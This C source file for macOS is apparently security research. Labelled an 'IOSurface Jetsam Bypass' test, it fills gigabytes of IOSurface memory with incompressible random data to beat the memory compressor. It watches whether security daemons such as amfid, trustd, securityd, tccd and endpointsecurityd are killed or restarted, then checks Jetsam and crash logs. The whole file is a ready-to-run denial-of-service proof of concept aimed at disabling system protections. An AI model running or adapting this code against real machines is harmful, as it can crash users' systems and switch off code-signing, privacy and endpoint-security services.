/*
 * iosurface_jetsam_v2 — Incompressible IOSurface memory pressure test
 *
 * Unlike v1 which writes single bytes per page (highly compressible),
 * this version fills surfaces with random data to defeat the compressor.
 */

#include <IOSurface/IOSurface.h>
#include <CoreFoundation/CoreFoundation.h>
#include <mach/mach.h>
#include <sys/sysctl.h>
#include <signal.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <time.h>

#define MAX_SURFACES 256

static IOSurfaceRef surfaces[MAX_SURFACES];
static int surface_count = 0;
static volatile sig_atomic_t stop_flag = 0;

static void sigint_handler(int sig) { stop_flag = 1; }

static void get_memory_stats(uint64_t *free_mb, uint64_t *compressed_mb, uint64_t *total_mb) {
    vm_statistics64_data_t vmstat;
    mach_msg_type_number_t count = HOST_VM_INFO64_COUNT;
    host_statistics64(mach_host_self(), HOST_VM_INFO64, (host_info64_t)&vmstat, &count);
    uint64_t ps = vm_page_size;
    *free_mb = (vmstat.free_count * ps) >> 20;
    *compressed_mb = (vmstat.compressor_page_count * ps) >> 20;
    int64_t phys;
    size_t phys_len = sizeof(phys);
    sysctlbyname("hw.memsize", &phys, &phys_len, NULL, 0);
    *total_mb = phys >> 20;
}

static void print_mem(const char *label) {
    uint64_t f, c, t;
    get_memory_stats(&f, &c, &t);
    printf("[%s] free=%lluMB compressed=%lluMB total=%lluMB\n", label, f, c, t);
}

static const char *critical_daemons[] = {
    "amfid", "trustd", "secinitd", "securityd", "syspolicyd", "tccd",
    "sandboxd", "keybagd", "endpointsecurityd", "cryptexd",
    "intelligenceflowd", "assistantd", "WindowServer", "loginwindow", NULL
};

typedef struct { const char *name; pid_t pid; } dstate_t;
static dstate_t dstates[32];
static int dstate_count = 0;

static pid_t get_pid(const char *name) {
    char cmd[256];
    snprintf(cmd, sizeof(cmd), "pgrep -x '%s' 2>/dev/null", name);
    FILE *fp = popen(cmd, "r");
    if (!fp) return 0;
    char buf[32];
    pid_t pid = 0;
    if (fgets(buf, sizeof(buf), fp)) pid = atoi(buf);
    pclose(fp);
    return pid;
}

static void snapshot_daemons(void) {
    dstate_count = 0;
    for (int i = 0; critical_daemons[i]; i++) {
        dstates[i].name = critical_daemons[i];
        dstates[i].pid = get_pid(critical_daemons[i]);
        dstate_count++;
    }
}

static int check_changes(const char *label) {
    int changes = 0;
    for (int i = 0; i < dstate_count; i++) {
        pid_t cur = get_pid(dstates[i].name);
        if (dstates[i].pid > 0 && cur == 0) {
            printf("  [KILLED] %s (was PID %d)\n", dstates[i].name, dstates[i].pid);
            changes++;
        } else if (dstates[i].pid > 0 && cur != dstates[i].pid) {
            printf("  [RESTARTED] %s (was %d → %d)\n", dstates[i].name, dstates[i].pid, cur);
            changes++;
        }
    }
    if (changes == 0 && label) printf("[%s] All daemons stable\n", label);
    return changes;
}

static IOSurfaceRef create_surface(int mb) {
    int w = 1024, h = (mb * 1024 * 1024) / (w * 4);
    int bpr = w * 4, alloc = bpr * h, pf = 'BGRA';
    CFMutableDictionaryRef p = CFDictionaryCreateMutable(NULL, 0,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    CFNumberRef nw = CFNumberCreate(NULL, kCFNumberIntType, &w);
    CFNumberRef nh = CFNumberCreate(NULL, kCFNumberIntType, &h);
    CFNumberRef nb = CFNumberCreate(NULL, kCFNumberIntType, &bpr);
    CFNumberRef ns = CFNumberCreate(NULL, kCFNumberIntType, &alloc);
    CFNumberRef np = CFNumberCreate(NULL, kCFNumberIntType, &pf);
    CFDictionarySetValue(p, kIOSurfaceWidth, nw);
    CFDictionarySetValue(p, kIOSurfaceHeight, nh);
    CFDictionarySetValue(p, kIOSurfaceBytesPerRow, nb);
    CFDictionarySetValue(p, kIOSurfaceAllocSize, ns);
    CFDictionarySetValue(p, kIOSurfacePixelFormat, np);
    IOSurfaceRef s = IOSurfaceCreate(p);
    CFRelease(p); CFRelease(nw); CFRelease(nh); CFRelease(nb); CFRelease(ns); CFRelease(np);
    return s;
}

/* Fill with incompressible random data */
static void fault_random(IOSurfaceRef surface) {
    IOSurfaceLock(surface, 0, NULL);
    void *base = IOSurfaceGetBaseAddress(surface);
    size_t sz = IOSurfaceGetAllocSize(surface);
    /* arc4random_buf fills with crypto-quality random bytes — incompressible */
    arc4random_buf(base, sz);
    IOSurfaceUnlock(surface, 0, NULL);
}

static void release_all(void) {
    for (int i = 0; i < surface_count; i++) {
        if (surfaces[i]) { CFRelease(surfaces[i]); surfaces[i] = NULL; }
    }
    surface_count = 0;
}

int main(int argc, char *argv[]) {
    int total_mb = argc > 1 ? atoi(argv[1]) : 6144;
    int chunk_mb = 64;
    int count = total_mb / chunk_mb;
    if (count > MAX_SURFACES) count = MAX_SURFACES;

    printf("=== IOSurface Jetsam Bypass: INCOMPRESSIBLE Test ===\n");
    printf("Target: %d MB in %d x %d MB chunks (random data defeats compressor)\n\n",
           count * chunk_mb, count, chunk_mb);

    signal(SIGINT, sigint_handler);

    print_mem("baseline");
    snapshot_daemons();
    printf("[baseline] Tracking %d daemons\n\n", dstate_count);

    /* Allocate and fill with random data */
    struct timespec start, end;
    clock_gettime(CLOCK_MONOTONIC, &start);

    for (int i = 0; i < count && !stop_flag; i++) {
        surfaces[i] = create_surface(chunk_mb);
        if (!surfaces[i]) {
            printf("[!] Allocation FAILED at %d MB — system at limit\n", (i + 1) * chunk_mb);
            count = i;
            break;
        }
        surface_count = i + 1;
        fault_random(surfaces[i]);

        int total = (i + 1) * chunk_mb;
        if ((i + 1) % 8 == 0 || i == count - 1) {
            uint64_t f, c, t;
            get_memory_stats(&f, &c, &t);
            printf("[%4dMB] free=%lluMB comp=%lluMB", total, f, c);
            int ch = check_changes(NULL);
            if (ch > 0) printf(" *** DAEMON CHANGES ***");
            printf("\n");
        }
    }

    clock_gettime(CLOCK_MONOTONIC, &end);
    double elapsed = (end.tv_sec - start.tv_sec) + (end.tv_nsec - start.tv_nsec) / 1e9;

    printf("\n[*] Allocation complete: %d MB in %.2f seconds (%.0f MB/s)\n",
           surface_count * chunk_mb, elapsed, (surface_count * chunk_mb) / elapsed);
    print_mem("pressure");
    int changes = check_changes("pressure");

    /* Hold under pressure */
    printf("\n[*] Holding under pressure for 10 seconds...\n");
    for (int i = 0; i < 10 && !stop_flag; i++) {
        sleep(1);
        if ((i + 1) % 3 == 0) {
            print_mem("hold");
            changes += check_changes("hold");
        }
    }

    /* Check for Jetsam reports */
    printf("\n[*] Checking for JetsamEvent reports...\n");
    FILE *fp = popen("ls -lt /Library/Logs/DiagnosticReports/JetsamEvent* 2>/dev/null | head -5", "r");
    if (fp) {
        char buf[512]; int found = 0;
        while (fgets(buf, sizeof(buf), fp)) { printf("  %s", buf); found++; }
        pclose(fp);
        if (!found) printf("  None found\n");
    }

    /* Check for any .ips files from daemon crashes in last 2 minutes */
    printf("\n[*] Checking for recent crash reports...\n");
    fp = popen("find /Library/Logs/DiagnosticReports -name '*.ips' -newer /tmp/iosurface_jetsam_v2 2>/dev/null | head -10", "r");
    if (fp) {
        char buf[512]; int found = 0;
        while (fgets(buf, sizeof(buf), fp)) { printf("  %s", buf); found++; }
        pclose(fp);
        if (!found) printf("  None found\n");
    }

    /* Release */
    printf("\n[*] Releasing %d surfaces...\n", surface_count);
    release_all();
    usleep(1000000);
    print_mem("released");
    changes += check_changes("released");

    printf("\n=== SUMMARY ===\n");
    printf("Total allocated: %d MB (incompressible)\n", surface_count * chunk_mb);
    printf("Daemon changes detected: %d\n", changes);
    if (changes == 0) {
        printf("RESULT: System survived — Jetsam and compressor handled pressure\n");
    } else {
        printf("RESULT: *** DAEMON DISRUPTION DETECTED ***\n");
    }

    return 0;
}
